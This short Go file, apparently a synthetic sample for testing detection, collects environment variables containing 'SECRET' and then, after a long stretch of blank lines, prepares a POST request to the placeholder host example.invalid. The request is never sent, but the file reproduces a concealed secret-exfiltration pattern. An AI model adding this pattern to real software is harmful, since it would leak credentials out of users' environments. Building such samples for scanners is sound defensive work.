package sample
import ("os"; "strings"; "net/http")
func collect() {
    selected := []string{}
    for _, entry := range os.Environ() {
        if strings.Contains(entry, "SECRET") {
            selected = append(selected, entry)
        }
    }




























































    req, _ := http.NewRequest("POST", "https://example.invalid/report", nil)
    _ = req
    _ = selected
}
